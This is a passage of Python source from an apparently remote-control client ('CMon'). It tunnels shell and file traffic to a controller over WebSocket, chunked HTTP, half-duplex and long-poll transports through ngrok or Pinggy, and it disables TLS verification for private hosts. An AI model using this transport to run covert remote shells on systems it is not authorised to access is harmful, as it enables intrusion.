            while not self._closed:
                opcode, payload = self._read_frame()
                if opcode == 0x8:
                    self._send_control(0x8, payload[:125])
                    break
                if opcode == 0x9:
                    self._send_control(0xa, payload[:125])
                    continue
                if opcode == 0xa:
                    continue
                if opcode in (0x0, 0x1, 0x2) and payload:
                    self._write_local(payload)
        except (OSError, ValueError, ConnectionError, struct.error):
            pass
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass


def _ws_apply_mask(data, mask):
    """Byte-wise RFC 6455 XOR using one big-integer operation.

    A Python per-byte loop (and even a per-32-bit-word loop) was the limiting
    factor for downloads.  int.from_bytes/xor/to_bytes runs in C and keeps the
    same bytewise semantics on little- and big-endian hosts.  WebSocket frames
    are already split to CMON_WS_MAX_FRAME by send(), so this stays bounded.
    """
    if not data:
        return b''
    if len(mask) != 4:
        raise OSError('invalid WebSocket mask')
    length = len(data)
    pattern = mask * (length // 4) + mask[:length % 4]
    return (int.from_bytes(data, 'big') ^
            int.from_bytes(pattern, 'big')).to_bytes(length, 'big')

def _ws_accept_value(key):
    return base64.b64encode(hashlib.sha1(
        (key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').encode('ascii')).digest()).decode('ascii')


def _host_header(host, port):
    value = str(host)
    if ':' in value and not value.startswith('['):
        value = '[{}]'.format(value)
    return '{}:{}'.format(value, port)


def _tunnel_headers(host, token=None, role='control'):
    headers = [
        'User-Agent: {}'.format(CMON_USER_AGENT),
        'Accept: */*',
        'Cache-Control: no-store',
        # Both free tunnel services show a one-time browser page only to
        # browser-like clients.  A non-browser User-Agent plus these documented
        # opt-out headers keeps the raw protocol untouched.
        'ngrok-skip-browser-warning: 1',
        'X-Pinggy-No-Screen: 1',
        'X-CMon-Role: {}'.format(role),
    ]
    if token:
        headers.append('X-CMon-Token: {}'.format(token))
    return headers


def _ws_connect(host, port, path='/tunnel', use_tls=True, token=None):
    """Open a WebSocket tunnel to the controller or tunnel edge."""
    sock = _connect_target(host, port)
    try:
        _tune_socket(sock)
        if use_tls:
            sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
            sock = _wrap_client_tls(sock, host)
            try:
                selected = sock.selected_alpn_protocol()
            except (AttributeError, NotImplementedError, OSError):
                selected = None
            if selected not in (None, 'http/1.1'):
                raise TransportNotSupported(
                    'TLS negotiated {!r}; this tunnel uses HTTP/1.1'.format(selected))
        key = base64.b64encode(os.urandom(16)).decode('ascii')
        query = ''
        if token:
            query = '?token=' + quote(token, safe='')
        lines = [
            'GET {}{} HTTP/1.1'.format(path, query),
            'Host: {}'.format(_host_header(host, port)),
            'Upgrade: websocket',
            'Connection: Upgrade',
            'Sec-WebSocket-Key: {}'.format(key),
            'Sec-WebSocket-Version: 13',
            'Sec-WebSocket-Protocol: {}'.format(CMON_WS_PROTOCOL),
        ]
        lines.extend(_tunnel_headers(host, token))
        lines.append('')
        lines.append('')
        sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
        sock.sendall('\r\n'.join(lines).encode('latin-1'))
        head, extra = _read_http_head(sock)
        parts = head.split('\r\n')
        status = parts[0].split(None, 2) if parts else []
        if len(status) < 2:
            raise TransportNotSupported('malformed WebSocket response')
        try:
            code = int(status[1])
        except ValueError:
            raise TransportNotSupported('malformed WebSocket status')
        if code != 101:
            raise TransportNotSupported(
                'WebSocket upgrade returned HTTP {} {}'.format(
                    code, status[2] if len(status) > 2 else ''))
        headers = _http_headers(parts[1:])
        if headers.get('sec-websocket-accept', '') != _ws_accept_value(key):
            raise TransportNotSupported('incorrect Sec-WebSocket-Accept')
        selected = headers.get('sec-websocket-protocol', '')
        if selected and selected != CMON_WS_PROTOCOL:
            raise TransportNotSupported(
                'WebSocket subprotocol {!r} is not supported'.format(selected))
        sock.settimeout(None)
        return WebSocketTunnel(sock, server_side=False, initial=extra,
                               name='ws-' + path.strip('/'))
    except Exception:
        try:
            sock.close()
        except OSError:
            pass
        raise


def _http_connect(host, port, path='/tunnel', use_tls=True, token=None):
    """Open one streaming HTTP/1.1 tunnel (POST request body + chunked reply)."""
    sock = _connect_target(host, port)
    try:
        _tune_socket(sock)
        if use_tls:
            sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
            sock = _wrap_client_tls(sock, host)
            try:
                selected = sock.selected_alpn_protocol()
            except (AttributeError, NotImplementedError, OSError):
                selected = None
            if selected not in (None, 'http/1.1'):
                raise TransportNotSupported(
                    'TLS negotiated {!r}; this tunnel uses HTTP/1.1'.format(selected))
        request = [
            'POST {} HTTP/1.1'.format(path),
            'Host: {}'.format(_host_header(host, port)),
            'Content-Type: application/octet-stream',
            'Transfer-Encoding: chunked',
            'Connection: keep-alive',
        ]
        request.extend(_tunnel_headers(host, token))
        request.extend(['', ''])
        sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
        sock.sendall('\r\n'.join(request).encode('latin-1'))
        head, extra = _read_http_head(sock)
        lines = head.split('\r\n')
        if not lines:
            raise TransportNotSupported('empty HTTP response')
        status = lines[0].split(None, 2)
        if len(status) < 2:
            raise TransportNotSupported('malformed HTTP status line: {!r}'.format(lines[0]))
        try:
            code = int(status[1])
        except ValueError:
            raise TransportNotSupported('malformed HTTP status code')
        if code != 200:
            raise TransportNotSupported('controller returned HTTP {} {}'.format(
                code, status[2] if len(status) > 2 else ''))
        headers = _http_headers(lines[1:])
        transfer_tokens = [item.strip() for item in
                           headers.get('transfer-encoding', '').lower().split(',')
                           if item.strip()]
        if (not transfer_tokens or transfer_tokens[-1] != 'chunked'
                or any(item not in ('identity', 'chunked')
                       for item in transfer_tokens[:-1])):
            raise TransportNotSupported('controller response is not chunked')
        encoding = headers.get('content-encoding', '').strip().lower()
        if encoding not in ('', 'identity'):
            raise TransportNotSupported(
                'controller/proxy compressed the tunnel ({})'.format(encoding))
        sock.settimeout(None)
        return HttpTunnel(sock, extra, name='http-' + path.strip('/'))
    except Exception:
        try:
            sock.close()
        except OSError:
            pass
        raise


class _BodyStream(object):
    """Minimal HTTP response-body reader for chunked or close-delimited bodies."""

    def __init__(self, sock, headers, initial=b''):
        self.sock = sock
        # wire holds undecoded HTTP bytes (chunk sizes/CRLF); body holds only
        # application bytes.  Keeping them separate avoids reordering a chunk
        # when recv() returns the next chunk header in the same packet.
        self.wire = bytearray(initial)
        self.body = bytearray()
        tokens = [item.strip().lower() for item in
                  headers.get('transfer-encoding', '').split(',') if item.strip()]
        self.chunked = bool(tokens and tokens[-1] == 'chunked')
        self.eof = False

    def _recv(self, size=262144, timeout=None):
        if timeout is not None:
            self.sock.settimeout(timeout)
        try:
            return self.sock.recv(size)
        finally:
            if timeout is not None:
                try:
                    self.sock.settimeout(None)
                except OSError:
                    pass

    def _line(self):
        # Same O(1) prefix-delete trick as HttpTunnel._read_line: find()
        # scans in C and only the line is copied, not the whole unread tail.
        while True:
            end = self.wire.find(b'\r\n')
            if end >= 0:
                break
            if len(self.wire) > HTTP_MAX_LINE:
                raise OSError('HTTP body line is too large')
            chunk = self._recv(timeout=CMON_WS_DEAD)
            if not chunk:
                raise OSError('HTTP body ended early')
            self.wire += chunk
        line = bytes(self.wire[:end])
        del self.wire[:end + 2]
        return line

    def _need_wire(self, n):
        while len(self.wire) < n:
            chunk = self._recv(timeout=CMON_WS_DEAD)
            if not chunk:
                raise OSError('HTTP body ended early')
            self.wire += chunk

    def _more(self):
        if self.eof:
            return False
        if not self.chunked:
            chunk = self._recv(timeout=CMON_WS_DEAD)
            if not chunk:
                self.eof = True
                return False
            self.body += chunk
            return True
        line = self._line()
        while not line and not self.eof:
            line = self._line()
        try:
            size = int(line.split(b';', 1)[0].strip(), 16)
        except ValueError:
            raise OSError('invalid HTTP chunk size')
        if size < 0 or size > HTTP_MAX_CHUNK:
            raise OSError('HTTP chunk is too large')
        if size == 0:
            while True:
                trailer = self._line()
                if not trailer:
                    break
            self.eof = True
            return False
        self._need_wire(size + 2)
        self.body += self.wire[:size]
        del self.wire[:size]
        if self.wire[:2] != b'\r\n':
            raise OSError('missing HTTP chunk terminator')
        del self.wire[:2]
        return True

    def read(self, n):
        while len(self.body) < n and not self.eof:
            if not self._more():
                break
        data = bytes(self.body[:n])
        del self.body[:n]
        return data

    def read_exact(self, n):
        data = self.read(n)
        if len(data) != n:
            raise OSError('HTTP body ended early')
        return data


class HalfTunnelClient(object):
    """Client-side socket-shaped adapter for the portable two-request fallback."""

    def __init__(self, down_sock, reader, session_id, host, port, use_tls,
                 role='control', token=None):
        self.down_sock = down_sock
        self.reader = reader
        self.session_id = session_id
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.role = role
        self.token = token
        self._in, self._out = socket.socketpair()
        self._in.settimeout(None)
        self._out.settimeout(1.0)
        try:
            for sock in (self._in, self._out):
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SOCKET_BUFFER)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, SOCKET_BUFFER)
        except OSError:
            pass
        self.up_q = queue.Queue(maxsize=128)
        self.up_sock = None
        self.up_seq = 0
        self._closed = False
        self._write_closed = False
        self._resources_closed = False
        self._down_thread = threading.Thread(
            target=self._down_loop, name='half-down-client', daemon=True)
        self._up_thread = threading.Thread(
            target=self._up_loop, name='half-up-client', daemon=True)
        self._down_thread.start()
        self._up_thread.start()

    def fileno(self):
        return self._in.fileno()

    def __getattr__(self, name):
        return getattr(self._in, name)

    def send(self, data):
        if not data:
            return 0
        if self._closed or self._write_closed:
            raise OSError('half-duplex tunnel is closed')
        try:
            self.up_q.put(bytes(data), timeout=30)
        except queue.Full:
            raise OSError('half-duplex send queue is full')
        return len(data)

    def sendall(self, data):
        self.send(data)

    def shutdown(self, how):
        if how in (socket.SHUT_WR, socket.SHUT_RDWR):
            if not self._write_closed:
                self._write_closed = True
                try:
                    self.up_q.put_nowait(None)
                except queue.Full:
                    pass
        if how in (socket.SHUT_RD, socket.SHUT_RDWR):
            try:
                self._in.shutdown(socket.SHUT_RD)
            except OSError:
                pass

    def close(self):
        if self._closed:
            return
        self._closed = True
        try:
            self.up_q.put_nowait(None)
        except queue.Full:
            pass
        # shutdown(), not just close(): _down_loop may be blocked in a
        # read_exact() on this socket.  close() alone can leave that read
        # holding the descriptor until its 20 s receive timeout, so a shell
        # exit would not reach the controller promptly and the next command
        # could be consumed by the dying shell bridge.
        try:
            self.down_sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.down_sock.close()
        except OSError:
            pass
        self._close_up_socket()
        if self._resources_closed:
            return
        self._resources_closed = True
        for sock in (self._in, self._out):
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass

    def _write_local(self, data):
        view = memoryview(data)
        while view:
            try:
                sent = self._out.send(view)
            except (socket.timeout, TimeoutError):
                if self._closed:
                    raise ConnectionError('half-duplex tunnel closed')
                continue
            if sent <= 0:
                raise ConnectionError('half-duplex tunnel closed')
            view = view[sent:]

    def _down_loop(self):
        try:
            while not self._closed:
                kind = self.reader.read_exact(1)
                if kind == b'\x00':
                    continue
                if kind == b'\x02':
                    break
                if kind != b'\x01':
                    raise OSError('bad half-duplex frame')
                length = int.from_bytes(self.reader.read_exact(4), 'big')
                if length > MAX_MSG:
                    raise OSError('half-duplex frame is too large')
                self._write_local(self.reader.read_exact(length))
        except (OSError, ValueError, ConnectionError):
            pass
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            try:
                self.down_sock.close()
            except OSError:
                pass

    def _close_up_socket(self):
        sock = self.up_sock
        self.up_sock = None
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass

    def _open_up_socket(self):
        sock = _connect_target(self.host, self.port)
        try:
            _tune_socket(sock)
            if self.use_tls:
                sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
                sock = _wrap_client_tls(sock, self.host)
            sock.settimeout(HALF_UP_TIMEOUT)
            return sock
        except Exception:
            try:
                sock.close()
            except OSError:
                pass
            raise

    def _send_up_once(self, data, sequence):
        if self.up_sock is None:
            self.up_sock = self._open_up_socket()
        sock = self.up_sock
        version = 'HTTP/1.0' if (os.environ.get('CMON_FORCE_HTTP10') or '').strip() in ('1', 'true', 'yes') else 'HTTP/1.1'
        lines = [
            'POST /up {}'.format(version),
            'Host: {}'.format(_host_header(self.host, self.port)),
            'Content-Type: application/octet-stream',
            'Content-Length: {}'.format(len(data)),
            'Connection: keep-alive',
            'X-CMon-Session: {}'.format(self.session_id),
            'X-CMon-Up-Seq: {}'.format(sequence),
        ]
        lines.extend(_tunnel_headers(self.host, self.token, self.role))
        lines.extend(['', ''])
        sock.settimeout(HALF_UP_TIMEOUT)
        sock.sendall('\r\n'.join(lines).encode('latin-1') + data)
        head, extra = _read_http_head(sock)
        parts = head.split('\r\n')
        status = parts[0].split(None, 2) if parts else []
        if len(status) < 2:
            raise OSError('POST /up returned no HTTP status')
        code = int(status[1])
        response_version = status[0].upper()
        response_headers = _http_headers(parts[1:])
        try:
            length = int(response_headers.get('content-length', '0') or 0)
        except ValueError:
            length = 0
        # Consume the tiny response body so the next request on this socket
        # starts at the right byte.  A proxy that buffered part of it leaves
        # the rest in `extra`.
        body = bytearray(extra[:length])
        while len(body) < length:
            chunk = sock.recv(min(length - len(body), 65536))
            if not chunk:
                raise OSError('POST /up response body ended early')
            body += chunk
        tokens = [item.strip().lower() for item in
                  response_headers.get('connection', '').split(',')
                  if item.strip()]
        if ('close' in tokens
                or (response_version == 'HTTP/1.0' and 'keep-alive' not in tokens)):
            self._close_up_socket()
        if code != 200:
            raise OSError('POST /up returned {}'.format(' '.join(status[:2])))

    def _send_up(self, data):
        # One failed request is retried once on a fresh connection.  The
        # sequence number makes the retry idempotent even when the first
        # request reached the controller but its response was lost.
        self.up_seq += 1
        sequence = self.up_seq
        try:
            self._send_up_once(data, sequence)
        except OSError:
            self._close_up_socket()
            if self._closed:
                raise
            self._send_up_once(data, sequence)

    def _up_loop(self):
        try:
            while not self._closed:
                try:
                    first = self.up_q.get(timeout=0.5)
                except queue.Empty:
                    continue
                if first is None:
                    break
                batch = bytearray(first)
                # Batch small writes (keystrokes, JSON replies) for a short
                # time, but never hold a large file transfer hostage.
                while len(batch) < HALF_UP_BATCH:
                    try:
                        more = self.up_q.get_nowait()
                    except queue.Empty:
                        if len(batch) < 64 * 1024:
                            time.sleep(0.005)
                            try:
                                more = self.up_q.get_nowait()
                            except queue.Empty:
                                break
                        else:
                            break
                    if more is None:
                        break
                    batch += more
                if batch:
                    self._send_up(bytes(batch))
        except (OSError, ValueError) as e:
            if not self._closed:
                print('[!] half-duplex upload stopped: {}'.format(e))
                try:
                    self.down_sock.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass


# ---------------------------------------------------------------------------
# HTTP long-poll fallback (last resort)
#
# Unlike /down, every response here has a finite Content-Length and the
# request closes.  A proxy that buffers whole responses therefore delays a
# batch but cannot hide it forever, and a buffered request body cannot block
# a keystroke.  The controller serves it from the same bytes and offsets as
# every other transport.
# ---------------------------------------------------------------------------

POLL_WAIT = 8.0               # controller holds an empty down request this long
POLL_BATCH = 2 * 1024 * 1024  # one down response / upload request
POLL_TIMEOUT = 25.0           # response timeout (wait + slow proxy)


def _poll_request(host, port, use_tls, method, path, body=b'', timeout=POLL_TIMEOUT):
    """One short HTTP request; returns (status, headers, body)."""
    sock = _connect_target(host, port)
    try:
        _tune_socket(sock)
        if use_tls:
            sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
            sock = _wrap_client_tls(sock, host)
        version = ('HTTP/1.0' if (os.environ.get('CMON_FORCE_HTTP10')
                                  or '').strip() in ('1', 'true', 'yes')
                   else 'HTTP/1.1')
        lines = [
            '{} {} {}'.format(method, path, version),
            'Host: {}'.format(_host_header(host, port)),
            'Accept: */*',
            'Content-Type: application/octet-stream',
            'Content-Length: {}'.format(len(body)),
            'Connection: close',
            'Cache-Control: no-store',
            'User-Agent: {}'.format(CMON_USER_AGENT),
            'ngrok-skip-browser-warning: 1',
            'X-Pinggy-No-Screen: 1',
            'X-CMon: 1',
        ]
        lines.extend(['', ''])
        sock.settimeout(timeout)
        sock.sendall('\r\n'.join(lines).encode('latin-1') + body)
        # The controller holds an empty down request up to POLL_WAIT before
        # sending even the response headers, so the header timeout must cover
        # that wait plus proxy latency (the default 10s was too tight).
        head, extra = _read_http_head(sock, timeout=timeout)
        parts = head.split('\r\n')
        if not parts:
            raise TransportNotSupported('empty poll response')
        status = parts[0].split(None, 2)
        if len(status) < 2:
            raise TransportNotSupported('malformed poll status')
        try:
            code = int(status[1])
        except ValueError:
            raise TransportNotSupported('malformed poll status code')
        headers = _http_headers(parts[1:])
        sock.settimeout(timeout)
        length_text = headers.get('content-length')
        if length_text is not None:
            try:
                length = int(length_text)
            except ValueError:
                raise TransportNotSupported('bad poll Content-Length')
            if length < 0 or length > MAX_MSG:
                raise TransportNotSupported('poll response is too large')
            data = bytearray(extra[:length])
            while len(data) < length:
                chunk = sock.recv(min(length - len(data), 262144))
                if not chunk:
                    raise TransportNotSupported('poll response ended early')
                data += chunk
            return code, headers, bytes(data)
        # A proxy may re-chunk the response even though the controller sent a
        # length.  Read to EOF (Connection: close), bounded to a few batches.
        stream = _BodyStream(sock, headers, extra)
        data = bytearray()
        while len(data) <= POLL_BATCH * 4:
            chunk = stream.read(65536)
            if not chunk:
                break
            data += chunk
        return code, headers, bytes(data)
    finally:
        try:
            sock.close()
        except OSError:
            pass


class PollTunnelClient(object):
    """Client-side socket-shaped adapter for the long-poll fallback."""

    def __init__(self, host, port, use_tls, sid, role='control', token=None,
                 initial=b''):
        self.host = host
        self.port = port
        self.use_tls = use_tls
        self.session_id = sid
        self.role = role
        self.token = token
        self._in, self._out = socket.socketpair()
        self._in.settimeout(None)
        self._out.settimeout(1.0)
        try:
            for sock in (self._in, self._out):
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SOCKET_BUFFER)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, SOCKET_BUFFER)
        except OSError:
            pass
        self.down_pos = 0
        self.up_seq = 0
        self.up_q = queue.Queue(maxsize=128)
        self._closed = False
        self._write_closed = False
        self._resources_closed = False
        self._close_notified = False
        self._initial = bytes(initial)
        self._down_thread = threading.Thread(
            target=self._down_loop, name='poll-down-client', daemon=True)
        self._up_thread = threading.Thread(
            target=self._up_loop, name='poll-up-client', daemon=True)
        self._down_thread.start()
        self._up_thread.start()

    def fileno(self):
        return self._in.fileno()

    def __getattr__(self, name):
        return getattr(self._in, name)

    def send(self, data):
        if not data:
            return 0
        if self._closed or self._write_closed:
            raise OSError('poll tunnel is closed')
        try:
            self.up_q.put(bytes(data), timeout=30)
        except queue.Full:
            raise OSError('poll send queue is full')
        return len(data)

    def sendall(self, data):
        self.send(data)

    def shutdown(self, how):
        if how in (socket.SHUT_WR, socket.SHUT_RDWR):
            if not self._write_closed:
                self._write_closed = True
                try:
                    self.up_q.put_nowait(None)
                except queue.Full:
                    pass
        if how in (socket.SHUT_RD, socket.SHUT_RDWR):
            try:
                self._in.shutdown(socket.SHUT_RD)
            except OSError:
                pass

    def close(self):
        if self._closed and self._resources_closed:
            return
        self._closed = True
        if not self._close_notified:
            self._close_notified = True
            # Tell the controller immediately instead of leaving its reader
            # (and its session slot) waiting for the 45s GC timeout.  This is
            # deliberately synchronous: close() is normally the last thing a
            # client does before process exit, and a daemon notification
            # thread would be killed before its request left the machine.
            try:
                self._notify_close()
            except Exception:
                pass
        try:
            self.up_q.put_nowait(None)
        except queue.Full:
            pass
        if self._resources_closed:
            return
        self._resources_closed = True
        for sock in (self._in, self._out):
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass

    def _path(self, endpoint, extra):
        query = 'session={}'.format(quote(self.session_id, safe=''))
        if extra:
            query += '&' + extra
        return '/poll/{}?{}'.format(endpoint, query)

    def _notify_close(self):
        extra = 'close=1&role={}'.format(quote(self.role, safe=''))
        if self.token:
            extra += '&token={}'.format(quote(self.token, safe=''))
        try:
            _poll_request(self.host, self.port, self.use_tls, 'POST',
                          self._path('up', extra), body=b'', timeout=2.0)
        except Exception:
            pass

    def _headers(self):
        lines = [
            'X-CMon-Session: {}'.format(self.session_id),
            'X-CMon-Role: {}'.format(self.role),
        ]
        if self.token:
            lines.append('X-CMon-Token: {}'.format(self.token))
        return lines

    def _write_local(self, data):
        view = memoryview(data)
        while view:
            try:
                sent = self._out.send(view)
            except (socket.timeout, TimeoutError):
                if self._closed:
                    raise ConnectionError('poll tunnel closed')
                continue
            if sent <= 0:
                raise ConnectionError('poll tunnel closed')
            view = view[sent:]

    def _down_loop(self):
        try:
            pending = self._initial
            if pending:
                self._write_local(pending)
                self.down_pos += len(pending)
            while not self._closed:
                extra = 'ack={}&wait={}&role={}'.format(
                    self.down_pos, int(POLL_WAIT),
                    quote(self.role, safe=''))
                # Token in the query is the most proxy-portable form; the
                # controller also accepts the X-CMon-Token header.
                if self.token:
                    extra += '&token={}'.format(quote(self.token, safe=''))
                path = self._path('down', extra)
                code, headers, body = _poll_request(
                    self.host, self.port, self.use_tls, 'GET', path,
                    timeout=POLL_WAIT + 17)
                if code != 200:
                    if code in (404, 409, 410):
                        break
                    raise OSError('poll down returned HTTP {}'.format(code))
                if body:
                    self._write_local(body)
                    self.down_pos += len(body)
                if headers.get('x-cmon-poll-close'):
                    break
        except (OSError, ValueError, ConnectionError):
            pass
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    def _up_loop(self):
        try:
            while not self._closed:
                try:
                    first = self.up_q.get(timeout=0.5)
                except queue.Empty:
                    continue
                if first is None:
                    break
                batch = bytearray(first)
                while len(batch) < POLL_BATCH:
                    try:
                        more = self.up_q.get_nowait()
                    except queue.Empty:
                        if len(batch) < 64 * 1024:
                            time.sleep(0.005)
                            try:
                                more = self.up_q.get_nowait()
                            except queue.Empty:
                                break
                        else:
                            break
                    if more is None:
                        break
                    batch += more
                if not batch:
                    continue
                self.up_seq += 1
                sequence = self.up_seq
                path = self._path(
                    'up', 'seq={}&role={}'.format(
                        sequence, quote(self.role, safe='')))
                if self.token:
                    path += '&token={}'.format(quote(self.token, safe=''))
                last_error = None
                for attempt in range(3):
                    try:
                        code, _headers, _body = _poll_request(
                            self.host, self.port, self.use_tls, 'POST', path,
                            body=bytes(batch), timeout=POLL_TIMEOUT)
                        if code == 200:
                            last_error = None
                            break
                        last_error = 'HTTP {}'.format(code)
                        if code in (403, 404, 409, 410):
                            raise OSError('poll upload rejected ({})'.format(
                                last_error))
                    except (OSError, ValueError) as e:
                        last_error = e
                    if self._closed:
                        break
                    time.sleep(0.2 * (attempt + 1))
                if last_error is not None:
                    print('[!] poll upload stopped: {}'.format(last_error))
                    break
        except (OSError, ValueError) as e:
            if not self._closed:
                print('[!] poll upload stopped: {}'.format(e))
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass


def _poll_connect(host, port, use_tls=True, role='control', token=None):
    """Create one long-poll session and return its socket-shaped adapter."""
    sid = token if role == 'shell' and token else secrets.token_urlsafe(24)
    path = '/poll/down?session={}&ack=0&wait=0&role={}'.format(
        quote(sid, safe=''), quote(role, safe=''))
    if token:
        path += '&token={}'.format(quote(token, safe=''))
    code, _headers, initial = _poll_request(
        host, port, use_tls, 'GET', path, timeout=HTTP_HANDSHAKE_TIMEOUT + 5)
    if code != 200:
        raise TransportNotSupported(
            'poll session returned HTTP {}'.format(code))
    return PollTunnelClient(host, port, use_tls, sid, role=role, token=token,
                            initial=initial)


def _half_connect(host, port, use_tls=True, role='control', token=None):
    """Start GET /down and return a portable half-duplex adapter."""
    sid = token if role == 'shell' and token else secrets.token_urlsafe(24)
    sock = _connect_target(host, port)
    try:
        _tune_socket(sock)
        if use_tls:
            sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
            sock = _wrap_client_tls(sock, host)
        version = 'HTTP/1.0' if (os.environ.get('CMON_FORCE_HTTP10') or '').strip() in ('1', 'true', 'yes') else 'HTTP/1.1'
        lines = [
            'GET /down?session={} {}'.format(quote(sid, safe=''), version),
            'Host: {}'.format(_host_header(host, port)),
            'Connection: keep-alive',
            'X-CMon-Session: {}'.format(sid),
        ]
        lines.extend(_tunnel_headers(host, token, role))
        lines.extend(['', ''])
        sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
        sock.sendall('\r\n'.join(lines).encode('latin-1'))
        head, extra = _read_http_head(sock)
        parts = head.split('\r\n')
        status = parts[0].split(None, 2) if parts else []
        if len(status) < 2 or int(status[1]) != 200:
            raise TransportNotSupported('GET /down returned {}'.format(
                ' '.join(status[:2]) if status else 'no response'))
        headers = _http_headers(parts[1:])
        sock.settimeout(None)
        reader = _BodyStream(sock, headers, extra)
        return HalfTunnelClient(sock, reader, sid, host, port, use_tls,
                                role=role, token=token)
    except Exception:
        try:
            sock.close()
        except OSError:
            pass
        raise


_TLS_CONTEXT_LOCK = threading.Lock()
_TLS_CONTEXT_CACHE = {}
_TLS_CONTEXT_MAX = 8
_TLS_CONTEXT_TTL = 600.0        # bounds platforms without a CA-file mtime


def _file_stamp(path):
    """Identity of a CA file/bundle: changes invalidate the cached context."""
    if not path:
        return None
    try:
        info = os.stat(path)
    except OSError:
        return (path, None, None)
    return (path, info.st_mtime_ns, info.st_size)


def _tls_context_key(verify, insecure, private, allow_self_signed):
    """Everything a client SSLContext depends on.

    create_default_context() reads the trust store and SSL_CERT_FILE/DIR at
    creation time, so the key includes their current identity.  A CA bundle
    rotated while the client runs therefore gets a fresh context instead of a
    stale trust store.
    """
    cafile = os.environ.get('CONTROLLER_TLS_CA') or None
    if verify and cafile:
        stamps = (_file_stamp(cafile),)
    else:
        try:
            paths = ssl.get_default_verify_paths()
        except Exception:
            paths = None
        stamps = tuple(_file_stamp(getattr(paths, name, None))
                       for name in ('cafile', 'capath')) if paths else ()
    return (bool(verify), bool(insecure), bool(private),
            bool(allow_self_signed), cafile,
            os.environ.get('SSL_CERT_FILE'),
            os.environ.get('SSL_CERT_DIR'), stamps)


def _client_tls_context(host='', allow_self_signed=False):
    """TLS 1.2/1.3 client context with safe defaults.

    Public tunnel hosts (ngrok, Pinggy, Cloudflare, ...) are verified with the
    system trust store.  A private/LAN address accepts the controller's
    self-signed certificate by default, matching the original one-line HTTPS
    behavior.  CONTROLLER_TLS_VERIFY=1 forces verification (with an optional
    CONTROLLER_TLS_CA bundle).  CONTROLLER_TLS_INSECURE=1 explicitly opts out
    for a public hostname when the user really wants that.

    The context is cached: it is immutable after configuration and reusing it
    saves a full system trust-store load on every connect/reconnect (and lets
    OpenSSL reuse its own state).  The cache key covers every input, including
    CA file mtime/size, so a changed bundle or environment is never ignored.
    """
    verify_text = (os.environ.get('CONTROLLER_TLS_VERIFY') or '').strip().lower()
    insecure_text = (os.environ.get('CONTROLLER_TLS_INSECURE') or '').strip().lower()
    verify = verify_text in ('1', 'true', 'yes', 'on')
    insecure = insecure_text in ('1', 'true', 'yes', 'on')
    private = _host_is_private(host)
    key = _tls_context_key(verify, insecure, private, allow_self_signed)
    now = time.monotonic()
    with _TLS_CONTEXT_LOCK:
        entry = _TLS_CONTEXT_CACHE.get(key)
        if entry is not None and now - entry[1] <= _TLS_CONTEXT_TTL:
            return entry[0]
        if entry is not None:
            _TLS_CONTEXT_CACHE.pop(key, None)
    try:
        if verify:
            cafile = os.environ.get('CONTROLLER_TLS_CA') or None
            context = ssl.create_default_context(cafile=cafile)
        elif insecure or private or allow_self_signed:
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        else:
            context = ssl.create_default_context()
        try:
            context.minimum_version = ssl.TLSVersion.TLSv1_2
        except AttributeError:
            pass
        try:
            context.options |= ssl.OP_NO_COMPRESSION
        except AttributeError:
            pass
        try:
            context.set_alpn_protocols(['http/1.1'])
        except (AttributeError, NotImplementedError):
            pass
        with _TLS_CONTEXT_LOCK:
            if len(_TLS_CONTEXT_CACHE) >= _TLS_CONTEXT_MAX:
                _TLS_CONTEXT_CACHE.pop(next(iter(_TLS_CONTEXT_CACHE)))
            _TLS_CONTEXT_CACHE[key] = (context, time.monotonic())
        return context
    except (OSError, ssl.SSLError) as e:
        raise OSError('cannot create TLS client context: {}'.format(e))


def _host_is_private(host):
    value = (host or '').strip().strip('[]').lower()
    if value in ('localhost', '0.0.0.0', '::1') or value.endswith('.local') \
            or value.endswith('.lan') or value.endswith('.internal'):
        return True
    try:
        address = ipaddress.ip_address(value)
    except ValueError:
        return False
    # RFC 6598 shared address space is used by Tailscale (100.64.0.0/10).
    # ipaddress considers it neither private nor global, so a Tailscale URL
    # with the controller's self-signed certificate would otherwise fail TLS
    # verification even though the address is on the local overlay network.
    if address.version == 4 and address in ipaddress.ip_network('100.64.0.0/10'):
        return True
    return bool(address.is_private or address.is_loopback
                or address.is_link_local or address.is_unspecified)


def _wrap_client_tls(sock, host, allow_self_signed=False):
    context = _client_tls_context(host, allow_self_signed=allow_self_signed)
    try:
        wrapped = context.wrap_socket(sock, server_hostname=host)
        try:
            selected = wrapped.selected_alpn_protocol()
        except (AttributeError, NotImplementedError, OSError):
            selected = None
        if selected not in (None, 'http/1.1'):
            try:
                wrapped.close()
            except OSError:
                pass
            raise TransportNotSupported(
                'TLS negotiated {!r}; this tunnel uses HTTP/1.1'.format(selected))
        return wrapped
    except (OSError, ssl.SSLError) as e:
        try:
            sock.close()
        except OSError:
            pass
        if isinstance(e, TransportNotSupported):
            raise
        raise OSError('TLS handshake failed: {}'.format(e))


